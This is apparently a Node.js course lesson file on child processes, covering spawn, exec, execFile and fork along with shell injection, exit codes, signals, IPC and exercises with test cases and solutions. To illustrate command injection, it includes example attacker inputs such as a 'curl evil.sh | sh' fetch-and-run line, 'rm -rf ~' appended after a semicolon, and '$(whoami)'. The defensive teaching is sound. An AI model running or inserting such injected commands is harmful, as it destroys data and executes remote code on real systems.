import type { Lesson } from "@/types/content";

const childProcesses: Lesson = {
  slug: "child-processes",
  title: "Child Processes: spawn, exec, execFile and fork",
  level: "advanced",
  minutes: 40,
  summary: "Run other programs and isolated Node scripts with node:child_process: choosing spawn, exec, execFile or fork, streaming output, avoiding shell injection, exit codes and signals, timeouts, IPC and cleaning up process trees.",
  objectives: [
    "Choose between spawn, exec, execFile, fork and their Sync variants",
    "Pass arguments safely and explain why exec with user input enables shell injection",
    "Stream stdout/stderr, configure stdio and handle exit codes and signals",
    "Use timeouts and AbortSignal, and kill whole process trees",
    "Communicate with a forked Node process over the IPC channel",
  ],
  keyConcepts: ["spawn / exec / execFile / fork", "stdio: pipe, inherit, ignore", "Shell injection", "Arguments array", "Exit code vs signal", "AbortSignal and timeout", "IPC channel", "Process groups (detached)", "spawnSync / execFileSync"],

  what: `\`node:child_process\` starts **separate operating-system processes** from Node: other programs (\`git\`, \`ffmpeg\`, \`pg_dump\`, \`python3\`) or other Node scripts. A child process has its own PID, memory and event loop (if it is Node); it communicates with the parent through **stdin/stdout/stderr pipes**, exit codes, signals and, for Node children, an **IPC channel**.

| Function | Shell? | Output | Typical use |
|---|---|---|---|
| \`spawn(cmd, args, opts)\` | No (unless \`shell: true\`) | Streams | Long-running or large-output programs (\`ffmpeg\`, \`tar\`) |
| \`execFile(file, args, opts, cb)\` | No | Buffered string, capped by \`maxBuffer\` | Short commands with small output (\`git rev-parse HEAD\`) |
| \`exec(command, opts, cb)\` | **Yes** (\`/bin/sh -c\`, \`cmd.exe\`) | Buffered string | Trusted, fixed shell one-liners with pipes or globs |
| \`fork(modulePath, args, opts)\` | No | Streams + IPC | Another Node script you exchange messages with |
| \`spawnSync\`, \`execFileSync\`, \`execSync\` | Same as above | Blocks until exit | CLIs and build scripts, never in servers |

All asynchronous variants return a \`ChildProcess\` object, an \`EventEmitter\` with \`stdin\`, \`stdout\`, \`stderr\` streams, \`pid\`, \`kill()\` and events \`spawn\`, \`exit\`, \`close\`, \`error\` and \`message\`.`,

  why: `Backends constantly need capabilities that live outside JavaScript:

- **Media and documents**: transcoding uploads with \`ffmpeg\`, generating PDFs with a headless browser, thumbnails with ImageMagick.
- **Tooling**: build scripts, deployment CLIs, migration runners, \`git\` operations in CI services.
- **Isolation**: running untrusted or crash-prone code (a plugin, a template renderer, a legacy library with memory leaks) where a crash or leak must not take the server down. A process boundary gives you separate memory and the ability to kill it.
- **Other languages**: calling a Python model or a Go binary without rewriting it.

Getting it wrong is a classic security incident: \`exec(\`convert \${req.query.file} out.png\`)\` lets an attacker run any command on your server. It also causes outages: unbounded \`exec\` output crashes with \`maxBuffer\` errors, zombie processes accumulate when children are never killed, and synchronous \`execSync\` calls in request handlers freeze the event loop.`,

  how: `When you call \`spawn("ffmpeg", ["-i", "in.mp4", "out.webm"])\`:

1. libuv forks/execs (or uses \`posix_spawn\`; \`CreateProcess\` on Windows) the program found on \`PATH\`. **No shell is involved**: each array element arrives as one \`argv\` entry, so spaces, quotes and \`;\` are just characters.
2. By default (\`stdio: "pipe"\`) three pipes are created; \`child.stdout\` and \`child.stderr\` are Readable streams, \`child.stdin\` is Writable. Data flows with normal stream backpressure.
3. If the executable cannot be started (\`ENOENT\`, \`EACCES\`), the child emits \`'error'\` and never \`'spawn'\`.
4. When the process ends, \`'exit'\` fires with \`(code, signal)\`: either a numeric exit code (\`0\` = success) or the name of the signal that killed it (\`"SIGTERM"\`, \`"SIGKILL"\`), never both. \`'close'\` fires later, once all stdio streams have also ended, so use \`'close'\` when you need the complete output.

\`exec\` is \`spawn\` with \`shell: true\` plus buffering: it runs \`/bin/sh -c "<your string>"\`, so the **shell** parses the string, expanding \`$VARS\`, globs, \`;\`, \`&&\`, \`|\` and backticks. \`execFile\` buffers like \`exec\` but skips the shell. \`fork\` is \`spawn(process.execPath, [modulePath])\` plus an extra IPC pipe used by \`child.send()\` / \`process.on("message")\`.`,

  subtopics: [
    {
      title: "Choosing the right function",
      body: `- Need streaming output, a long-running process, or huge output? **spawn**.
- Need the whole (small) output of a short command as a string? **execFile** (promisified for \`await\`).
- Need shell features (pipes, globs, \`&&\`) on a **fixed, trusted** string? **exec**, or better, spawn each program and connect them with streams.
- Running another Node file and exchanging messages? **fork**.
- Writing a build script or CLI where blocking is fine? **spawnSync** / **execFileSync**.

\`execFile\` and \`exec\` buffer output up to \`maxBuffer\` (1 MiB by default); beyond that the child is killed and the callback receives an error. That is a feature: it bounds memory. For bigger output, stream with \`spawn\`.`,
    },
    {
      title: "Shell injection and safe arguments",
      body: `With \`exec\`, your string goes through a shell. If any part comes from a user, they can append commands:

\`\`\`js
exec(\`git log --author=\${name}\`); // name = "x; curl evil.sh | sh"
\`\`\`

The fix is to **not use a shell**: pass arguments as an array to \`execFile\` or \`spawn\`. Each element becomes exactly one argument; no characters are special. Also guard against **option injection**: a value like \`--upload-pack=evil\` starting with \`-\` can be interpreted as a flag. Validate inputs (allow-lists, regexes) and use \`--\` to end option parsing when the program supports it: \`execFile("git", ["log", "--", userPath])\`. Never set \`shell: true\` together with user input. On Windows, running \`.bat\`/\`.cmd\` files implicitly uses \`cmd.exe\`; since 2024 security releases Node refuses to spawn them without \`shell: true\`, so treat them as shell commands.`,
    },
    {
      title: "stdio options",
      body: `The \`stdio\` option configures the child's file descriptors 0, 1 and 2 (and more):

| Value | Meaning |
|---|---|
| \`"pipe"\` (default) | Create a pipe; available as \`child.stdout\` etc. You **must** consume it, or the child blocks once the pipe buffer (≈64 KiB) is full |
| \`"inherit"\` | Share the parent's terminal or log stream; output appears directly |
| \`"ignore"\` | Connect to \`/dev/null\` |
| a stream or fd | Redirect to an open file or socket |
| \`"ipc"\` | An IPC channel (used by \`fork\`) |

Example: \`spawn("npm", ["ci"], { stdio: "inherit" })\` shows npm's progress in your terminal. \`stdio: ["ignore", "pipe", "inherit"]\` reads stdout programmatically while letting errors through.`,
    },
    {
      title: "Exit codes, signals, timeouts and cancellation",
      body: `A child finishes with **either** an exit code (\`code\`) **or** a terminating signal (\`signal\`). Code \`0\` means success; non-zero meanings are program-specific (\`grep\` exits 1 for "no match", 2 for errors). When a shell runs a command killed by a signal, it reports exit code \`128 + signal number\` (137 = SIGKILL, 143 = SIGTERM), which is what you see from Docker and Kubernetes too.

\`timeout\` (ms) and \`killSignal\` options kill a stuck child automatically. All async functions accept \`signal\`: aborting an \`AbortController\` kills the child and rejects the promise with an \`AbortError\`. \`child.kill()\` sends \`SIGTERM\` by default; programs can trap it to clean up. \`SIGKILL\` cannot be trapped. On Windows, signals are emulated: \`kill()\` terminates the process forcefully.`,
    },
    {
      title: "fork and the IPC channel",
      body: `\`fork("./worker.js")\` starts a new Node process with an IPC channel. The parent calls \`child.send(msg)\` and listens with \`child.on("message")\`; the child uses \`process.send(msg)\` and \`process.on("message")\`. Messages are serialised as JSON by default (\`serialization: "advanced"\` uses the structured clone algorithm and supports \`Map\`, \`Set\`, \`BigInt\`, typed arrays). You can even send server or socket handles (\`child.send("socket", socket)\`), which is how \`node:cluster\` distributes connections. A child exits when its event loop is empty; an open IPC channel keeps it alive, so call \`process.disconnect()\` or \`child.disconnect()\` when done.`,
    },
    {
      title: "Killing process trees and avoiding zombies",
      body: `\`child.kill()\` signals only the direct child. If it started grandchildren (\`npm run\` → \`sh\` → \`node\`), they can survive as orphans. On Unix, start the child with \`detached: true\` so it leads a new **process group**, then kill the whole group with \`process.kill(-child.pid, "SIGTERM")\`. On Windows use \`taskkill /pid <pid> /T /F\`. Also make sure children die with the parent: forward \`SIGTERM\`/\`SIGINT\` from your shutdown handler. \`detached: true\` plus \`child.unref()\` and \`stdio: "ignore"\` is the opposite: it intentionally lets a background process outlive the parent.`,
    },
  ],

  syntax: {
    body: "The four async functions side by side, using the promise form of execFile:",
    code: {
      language: "javascript",
      code: `import { spawn, execFile, exec, fork } from "node:child_process";
import { promisify } from "node:util";
const execFileAsync = promisify(execFile);

// execFile: no shell, buffered, promise-friendly
const { stdout } = await execFileAsync("git", ["rev-parse", "--short", "HEAD"], { timeout: 5_000 });
console.log(stdout.trim()); // e.g. 3f9c2ab

// spawn: streams, for long-running or large output
const child = spawn("ffmpeg", ["-i", "in.mp4", "out.webm"], { stdio: ["ignore", "ignore", "pipe"] });
child.on("close", (code, signal) => console.log({ code, signal })); // { code: 0, signal: null }

// exec: runs through /bin/sh. Only for fixed, trusted strings.
exec("ls *.log | wc -l", (err, out) => console.log(out.trim()));

// fork: another Node script plus an IPC channel
const worker = fork("./thumbnail-worker.js");
worker.send({ file: "photo.jpg" });
worker.on("message", (msg) => console.log(msg)); // { ok: true, file: 'photo.jpg' }`,
    },
  },

  examples: [
    {
      id: "injection-demo",
      title: "Why a shell string is dangerous and an argument array is not",
      level: "basic",
      language: "javascript",
      runnable: true,
      code: `const filename = "report.txt; rm -rf ~"; // attacker-controlled input

// exec builds ONE string and hands it to /bin/sh -c, which splits on ';'.
const shellCommand = "cat " + filename;
console.log(shellCommand);
console.log(shellCommand.split(";").map((s) => s.trim())); // what the shell runs

// execFile/spawn pass an argv array straight to the program, no shell parsing.
const argv = ["cat", filename];
console.log(argv);
console.log("cat receives", argv.length - 1, "argument");`,
      expectedOutput: `cat report.txt; rm -rf ~
[ 'cat report.txt', 'rm -rf ~' ]
[ 'cat', 'report.txt; rm -rf ~' ]
cat receives 1 argument`,
      explanation: "With a shell, the `;` turns one command into two, and the second deletes the home directory. With an argument array, the whole string is one argument; `cat` simply reports that no file named `report.txt; rm -rf ~` exists. In Node: `execFile(\"cat\", [filename])` is safe, `exec(\"cat \" + filename)` is not.",
    },
    {
      id: "exit-interpretation",
      title: "Interpreting how a child process ended",
      level: "intermediate",
      language: "javascript",
      runnable: true,
      code: `const SIGNALS = { SIGINT: 2, SIGKILL: 9, SIGTERM: 15 };

// The ChildProcess 'exit' event gives (code, signal): exactly one is non-null.
function describe(code, signal) {
  if (signal) return \`killed by \${signal} (a shell would report \${128 + SIGNALS[signal]})\`;
  if (code === 0) return "succeeded";
  return \`failed with exit code \${code}\`;
}

console.log(describe(0, null));
console.log(describe(1, null));
console.log(describe(null, "SIGTERM"));
console.log(describe(null, "SIGKILL"));`,
      expectedOutput: `succeeded
failed with exit code 1
killed by SIGTERM (a shell would report 143)
killed by SIGKILL (a shell would report 137)`,
      explanation: "Code and signal are mutually exclusive. Exit code 137 in container logs means the process was SIGKILLed (often by the OOM killer or after a failed graceful shutdown); 143 means it received SIGTERM. Treat signals and non-zero codes as failures, but check program documentation: some tools use non-zero codes for normal outcomes (`grep` returns 1 when nothing matches).",
    },
    {
      id: "spawn-stream",
      title: "Advanced: streaming a long-running process with timeout and cancellation",
      level: "advanced",
      language: "javascript",
      filename: "transcode.mjs",
      code: `import { spawn } from "node:child_process";
import { once } from "node:events";
import { createInterface } from "node:readline";

export async function transcode(input, output, { signal } = {}) {
  const child = spawn("ffmpeg", ["-hide_banner", "-y", "-i", input, "-progress", "pipe:1", output], {
    stdio: ["ignore", "pipe", "pipe"],
    timeout: 10 * 60_000,   // kill after 10 minutes
    killSignal: "SIGKILL",
    signal,                 // abort -> kill + AbortError
  });

  let stderrTail = "";
  child.stderr.on("data", (chunk) => { stderrTail = (stderrTail + chunk).slice(-2000); });

  // ffmpeg writes "key=value" progress lines on stdout
  for await (const line of createInterface({ input: child.stdout })) {
    if (line.startsWith("out_time=")) console.log("progress", line.slice(9));
  }

  const [code, sig] = await once(child, "close");
  if (code !== 0) throw new Error(\`ffmpeg failed (\${sig ?? code}): \${stderrTail}\`);
}

await transcode("in.mp4", "out.webm");
// progress 00:00:01.000000
// progress 00:00:02.000000
// ... (one line per progress update, then resolves)`,
      explanation: "`spawn` streams output instead of buffering it, so memory stays flat for hours-long jobs. Both stdout and stderr are consumed (an unread pipe fills up and stalls the child). The `timeout` and `signal` options guarantee the child cannot hang forever, and only the last 2 KB of stderr are kept for the error message. `once(child, \"close\")` resolves with `[code, signal]` after the streams have drained. Note that a spawn failure (ffmpeg not installed) would emit 'error', which `once` turns into a rejection.",
    },
    {
      id: "fork-isolation",
      title: "Real-world: isolating a crash-prone renderer with fork",
      level: "real-world",
      language: "javascript",
      filename: "render-service.mjs",
      code: `// render-service.mjs (parent)
import { fork } from "node:child_process";

export function renderInChild(template, data, timeoutMs = 3_000) {
  return new Promise((resolve, reject) => {
    const child = fork(new URL("./render-child.mjs", import.meta.url), {
      serialization: "advanced",           // structured clone instead of JSON
      execArgv: ["--max-old-space-size=128"], // cap the child's heap
      timeout: timeoutMs,
    });
    child.once("message", (msg) => {
      msg.ok ? resolve(msg.html) : reject(new Error(msg.error));
      child.disconnect();                  // let the child exit
    });
    child.once("error", reject);
    child.once("exit", (code, signal) => {
      if (code !== 0) reject(new Error(\`renderer died: \${signal ?? code}\`));
    });
    child.send({ template, data });
  });
}

// render-child.mjs (child)
process.once("message", async ({ template, data }) => {
  try {
    const html = await renderTemplate(template, data); // third-party, sometimes leaks or crashes
    process.send({ ok: true, html });
  } catch (err) {
    process.send({ ok: false, error: err.message });
  }
});

// A template that triggers infinite recursion kills only the child:
// Error: renderer died: 134    (V8 aborted on heap exhaustion; the server keeps serving)`,
      explanation: "A process boundary gives true fault isolation: a memory leak, infinite loop or native crash affects only the child, which the parent can time out and kill. The cost is start-up time (a new Node process takes ~40 ms or more) and serialisation, so for hot paths keep a small pool of long-lived children, or use worker threads when isolation from crashes is not required.",
    },
  ],

  internals: `### fork/exec and copy-on-write

On Linux, libuv starts children with \`fork()\` + \`execve()\` (or \`posix_spawn\`/\`vfork\` where safe). \`fork\` duplicates the parent's address space lazily with **copy-on-write**, then \`execve\` replaces it with the new program. Inherited file descriptors are closed (\`CLOEXEC\`) except those you configured in \`stdio\`. On Windows, \`CreateProcess\` is used and there is no fork; that is why signals and \`detached\` behave differently there.

### Pipes and backpressure

Each \`"pipe"\` is an OS pipe with a kernel buffer (64 KiB on Linux). If you never read \`child.stdout\`, the child blocks in \`write()\` once the buffer is full and appears to hang. Node's streams apply normal backpressure, so a slow consumer slows the child instead of growing memory.

### The shell in exec

\`exec(cmd)\` is \`spawn("/bin/sh", ["-c", cmd])\` (\`process.env.ComSpec\` or \`cmd.exe /d /s /c\` on Windows). Everything shell-special in \`cmd\` is interpreted: \`; & | $() > < * ?\`, backticks and newlines. Escaping correctly is platform-specific and error-prone, which is why "no shell" is the robust fix.

### Zombies and reaping

When a child exits, the kernel keeps a small "zombie" entry until the parent reads its status with \`waitpid\`. libuv does this automatically via a \`SIGCHLD\` handler, then emits \`'exit'\`. Problems arise with **orphaned grandchildren** and with Node running as **PID 1** in a container: PID 1 must reap adopted orphans and forward signals, which Node does not do. Use \`docker run --init\` (tini) or an init process in production images.

### IPC

\`fork\` adds a Unix domain socket (named pipe on Windows) as an extra stdio entry. Messages are framed JSON lines or V8-serialised payloads. Handles (sockets, servers) are passed using \`SCM_RIGHTS\`, which duplicates the file descriptor into the child: this is how \`cluster\` hands connections to workers.`,

  mistakes: [
    {
      title: "Building shell commands from user input",
      explanation: "Interpolating user input into `exec` (or `spawn` with `shell: true`) allows command injection. Use `execFile`/`spawn` with an argument array, validate input, and end options with `--`.",
      wrong: { language: "javascript", code: `exec(\`convert \${req.query.file} -resize 200x200 thumb.png\`);` },
      right: { language: "javascript", code: `if (!/^[\\w-]+\\.(png|jpe?g)$/.test(file)) throw new Error("bad file name");
await execFileAsync("convert", ["--", path.join(UPLOADS, file), "-resize", "200x200", "thumb.png"]);` },
    },
    {
      title: "Using exec for large output",
      explanation: "`exec`/`execFile` buffer output in memory up to `maxBuffer` (1 MiB). A large `pg_dump` or log listing fails with `ERR_CHILD_PROCESS_STDIO_MAXBUFFER` and the child is killed. Stream with `spawn` and pipe into a file or response.",
      wrong: { language: "javascript", code: `const { stdout } = await execFileAsync("pg_dump", ["mydb"]); // multi-GB` },
      right: { language: "javascript", code: `const dump = spawn("pg_dump", ["mydb"], { stdio: ["ignore", "pipe", "inherit"] });
await pipeline(dump.stdout, createWriteStream("backup.sql"));` },
    },
    {
      title: "Not handling the 'error' event",
      explanation: "If the executable is missing (`ENOENT`) or not executable, the `ChildProcess` emits `'error'`. Without a listener, that becomes an uncaught exception that crashes the parent.",
      wrong: { language: "javascript", code: `const child = spawn("ffmpegg", args); // typo, no 'error' listener: crash` },
      right: { language: "javascript", code: `const child = spawn("ffmpeg", args);
child.on("error", (err) => log.error({ err }, "could not start ffmpeg"));` },
    },
    {
      title: "Calling execSync in a request handler",
      explanation: "The Sync variants block the event loop until the child exits. Every other request waits. They are fine in build scripts and CLIs only.",
    },
    {
      title: "Leaving pipes unread",
      explanation: "With the default `stdio: \"pipe\"`, a child writing lots of output blocks once the pipe buffer fills if nobody reads it. Consume the stream, redirect it to `\"inherit\"`, or `\"ignore\"` it.",
    },
  ],

  bestPractices: [
    "Default to `execFile`/`spawn` with an argument array; never pass user input to a shell.",
    "Validate and allow-list inputs, and use `--` to stop option parsing for user-supplied paths.",
    "Stream large or long-running output with `spawn`; keep `exec`/`execFile` for small output.",
    "Always set a `timeout` or `signal`, listen for `'error'`, and check both exit code and signal.",
    "Kill whole process groups on shutdown and run containers with an init process (`--init`).",
    "Use the Sync variants only in scripts and CLIs, never on a server's request path.",
    "Pass secrets via `env` rather than command-line arguments, which other users can see in `ps`.",
  ],

  interview: [
    {
      question: "What is the difference between spawn, exec, execFile and fork?",
      answer: "spawn starts a program without a shell and exposes stdout/stderr as streams; it suits long-running processes and large output. exec runs a command string through a shell and buffers output into a string (up to maxBuffer), so it supports pipes and globs but is vulnerable to injection. execFile is like exec without the shell: buffered output, arguments as an array. fork is a specialised spawn for Node scripts that also opens an IPC channel for send()/on('message').",
      level: "intermediate",
    },
    {
      question: "How do you prevent command injection when running external programs from Node?",
      answer: "Avoid the shell: use execFile or spawn with arguments as an array so each value is a single argv entry and shell metacharacters have no meaning. Validate inputs against allow-lists, guard against option injection by rejecting values starting with '-' or using '--', never set shell: true with untrusted data, and run the process with least privilege.",
      level: "intermediate",
    },
    {
      question: "A container shows exit code 137. What happened, and how is it different from 143?",
      answer: "Exit codes above 128 mean the process was killed by signal (code - 128). 137 = 128 + 9 = SIGKILL, typically from the OOM killer or from the orchestrator after the graceful-shutdown period expired. 143 = 128 + 15 = SIGTERM, a normal request to shut down. Node itself reports these in the 'exit' event as signal names ('SIGKILL'/'SIGTERM') with a null code.",
      level: "advanced",
    },
  ],

  exercises: [
    {
      kind: "code",
      id: "quote-posix-arg",
      title: "Quote an argument for a POSIX shell",
      difficulty: "medium",
      language: "javascript",
      prompt: `Sometimes you must produce a shell string (for example, a command shown to users or written to a script). Write \`quoteArg(arg)\` that makes any string safe as **one** POSIX shell argument by wrapping it in single quotes. Inside single quotes nothing is special except the single quote itself, which must be written as \`'\\''\` (close quote, escaped quote, reopen quote). Then write \`toCommand(argv)\` that quotes every element and joins them with spaces.`,
      requirements: ["Wrap each argument in single quotes", "Replace every `'` inside the argument with `'\\''`", "An empty string becomes `''`", "`toCommand` joins quoted arguments with single spaces"],
      input: `toCommand(["echo", "it's; rm -rf ~"])`,
      expectedOutput: `'echo' 'it'\\''s; rm -rf ~'`,
      starter: `function quoteArg(arg) {
  return '"' + arg + '"';
}

function toCommand(argv) {
  return argv.map(quoteArg).join(" ");
}
`,
      hints: [
        "Double quotes are not enough: `$`, backticks and `\\` are still interpreted inside them.",
        "Use `\"'\" + arg.replaceAll(\"'\", \"'\\\\''\") + \"'\"`.",
      ],
      tests: [
        { description: "plain word", call: `quoteArg("hello")`, expected: "'hello'" },
        { description: "metacharacters are neutralised", call: `quoteArg("$(whoami); ls")`, expected: "'$(whoami); ls'" },
        { description: "single quotes are escaped", call: `quoteArg("it's")`, expected: "'it'\\''s'" },
        { description: "empty argument", call: `quoteArg("")`, expected: "''", hidden: true },
        { description: "full command", call: `toCommand(["git", "log", "--author=O'Brien"])`, expected: "'git' 'log' '--author=O'\\''Brien'" },
      ],
      solution: `function quoteArg(arg) {
  return "'" + arg.replaceAll("'", "'\\\\''") + "'";
}

function toCommand(argv) {
  return argv.map(quoteArg).join(" ");
}`,
      explanation: "Single quotes disable every shell expansion, so the only character to handle is the quote itself: end the quoted section, add an escaped quote `\\'`, and start a new quoted section. Even so, prefer `execFile`/`spawn` with an array in Node: it avoids quoting entirely and is portable to Windows, whose `cmd.exe` quoting rules are completely different.",
    },
    {
      kind: "code",
      id: "classify-exit",
      title: "Classify child process results",
      difficulty: "easy",
      language: "javascript",
      prompt: `Write \`classifyExit(code, signal, okCodes = [0])\` that turns a child's \`'exit'\` arguments into a result object:

- killed by a signal → \`{ ok: false, reason: "signal", detail: signal, shellCode: 128 + number }\` using \`SIGINT=2\`, \`SIGKILL=9\`, \`SIGTERM=15\` (use \`null\` for \`shellCode\` if the signal is not in that table)
- code included in \`okCodes\` → \`{ ok: true, reason: "exit", detail: code }\`
- any other code → \`{ ok: false, reason: "exit", detail: code }\``,
      requirements: ["Check the signal first", "Support custom success codes (e.g. grep's 1 = no match)", "Return exactly the described object shapes"],
      starter: `function classifyExit(code, signal, okCodes = [0]) {
  return { ok: code === 0, reason: "exit", detail: code };
}
`,
      hints: [
        "If `signal` is non-null, the process did not exit normally: ignore `code`.",
        "Keep a lookup object `{ SIGINT: 2, SIGKILL: 9, SIGTERM: 15 }` and use `okCodes.includes(code)`.",
      ],
      tests: [
        { description: "success", call: "classifyExit(0, null)", expected: { ok: true, reason: "exit", detail: 0 } },
        { description: "failure code", call: "classifyExit(2, null)", expected: { ok: false, reason: "exit", detail: 2 } },
        { description: "SIGKILL", call: `classifyExit(null, "SIGKILL")`, expected: { ok: false, reason: "signal", detail: "SIGKILL", shellCode: 137 } },
        { description: "custom ok codes", call: "classifyExit(1, null, [0, 1])", expected: { ok: true, reason: "exit", detail: 1 } },
        { description: "unknown signal", call: `classifyExit(null, "SIGHUP")`, expected: { ok: false, reason: "signal", detail: "SIGHUP", shellCode: null }, hidden: true },
      ],
      solution: `function classifyExit(code, signal, okCodes = [0]) {
  const SIGNALS = { SIGINT: 2, SIGKILL: 9, SIGTERM: 15 };
  if (signal) {
    const n = SIGNALS[signal];
    return { ok: false, reason: "signal", detail: signal, shellCode: n === undefined ? null : 128 + n };
  }
  return { ok: okCodes.includes(code), reason: "exit", detail: code };
}`,
      explanation: "Node reports either a code or a signal. Handling the signal first avoids treating `code === null` as a failure code. Configurable success codes reflect real tools: `grep` and `diff` exit 1 for a normal \"no match\" or \"files differ\" result.",
    },
  ],

  quiz: [
    {
      id: "q-cp-choose",
      format: "single",
      category: "scenario",
      difficulty: "medium",
      prompt: "You need to stream a multi-gigabyte `pg_dump` into S3 from a Node service. Which function fits best?",
      options: ["exec", "execFile", "spawn", "execSync"],
      answer: 2,
      explanation: "spawn exposes stdout as a stream with backpressure; the exec variants buffer into memory up to maxBuffer and execSync blocks the event loop.",
      optionNotes: ["Buffers output and uses a shell.", "Buffers output (1 MiB default maxBuffer).", null, "Blocks the event loop and buffers output."],
    },
    {
      id: "q-cp-injection",
      format: "single",
      category: "bug",
      difficulty: "medium",
      prompt: "Which call is vulnerable to command injection if `branch` comes from a request?",
      options: [
        "`execFile(\"git\", [\"checkout\", branch])`",
        "`spawn(\"git\", [\"checkout\", branch])`",
        "`exec(\"git checkout \" + branch)`",
        "`spawnSync(\"git\", [\"checkout\", branch])`",
      ],
      answer: 2,
      explanation: "Only exec passes a string to a shell. The array-based calls hand `branch` to git as a single argument (still validate it to prevent option injection like `--orphan`).",
    },
    {
      id: "q-cp-exit-close",
      format: "boolean",
      category: "concept",
      difficulty: "hard",
      prompt: "When you need the complete stdout of a spawned process, listening to `'exit'` is sufficient; `'close'` is redundant.",
      answer: false,
      explanation: "'exit' can fire before the stdio streams have been fully read. 'close' fires after the process has exited **and** its stdio streams have closed.",
    },
    {
      id: "q-cp-137",
      format: "text",
      category: "completion",
      difficulty: "medium",
      prompt: "A process killed by SIGKILL (signal 9) is reported by shells and Docker with which exit code?",
      accepted: ["137"],
      explanation: "Shells report a signal-terminated process as 128 + signal number: 128 + 9 = 137.",
    },
    {
      id: "q-cp-fork",
      format: "multiple",
      category: "concept",
      difficulty: "medium",
      prompt: "Which statements about `fork()` are true? (Select all that apply)",
      options: [
        "It starts a new Node.js process",
        "It opens an IPC channel for child.send() / process.send()",
        "The child shares the parent's heap",
        "An open IPC channel keeps the child alive until disconnected",
      ],
      answers: [0, 1, 3],
      explanation: "fork spawns a separate Node process with its own memory plus an IPC channel. Shared heap is not possible across processes.",
    },
  ],

  recap: [
    "spawn streams, execFile buffers without a shell, exec buffers through a shell, fork runs Node with IPC.",
    "Never put user input in a shell string; use argument arrays, validation and `--`.",
    "A child ends with an exit code or a signal; 128 + N is how shells report signal N.",
    "Set timeouts or AbortSignals, handle 'error', and consume or redirect every pipe.",
    "Kill process groups on shutdown; use Sync variants only in scripts.",
  ],

  flashcards: [
    { id: "fc-cp-four", kind: "definition", front: "spawn vs execFile vs exec vs fork?", back: "spawn: streams, no shell. execFile: buffered, no shell. exec: buffered, via shell. fork: Node script + IPC channel." },
    { id: "fc-cp-injection", kind: "mistake", front: "Why is `exec(\"ls \" + userInput)` dangerous?", back: "The shell interprets `;`, `|`, `$()` etc., so input can append arbitrary commands. Use execFile/spawn with an args array." },
    { id: "fc-cp-close", kind: "concept", front: "'exit' vs 'close' on a ChildProcess?", back: "'exit' = process ended (code or signal). 'close' = process ended and all stdio streams closed; use it to know output is complete." },
    { id: "fc-cp-137", kind: "interview", front: "Exit code 137 vs 143?", back: "137 = killed by SIGKILL (often OOM or timeout); 143 = terminated by SIGTERM (graceful shutdown request)." },
    { id: "fc-cp-tree", kind: "syntax", front: "How do you kill a child and its descendants on Unix?", back: "Spawn with `detached: true` (new process group) and call `process.kill(-child.pid, \"SIGTERM\")`." },
  ],

  references: [
    { label: "Node.js API: Child process", url: "https://nodejs.org/api/child_process.html" },
    { label: "Node.js API: process signal events", url: "https://nodejs.org/api/process.html#signal-events" },
    { label: "OWASP: Command injection", url: "https://owasp.org/www-community/attacks/Command_Injection" },
  ],
};

export default childProcesses;
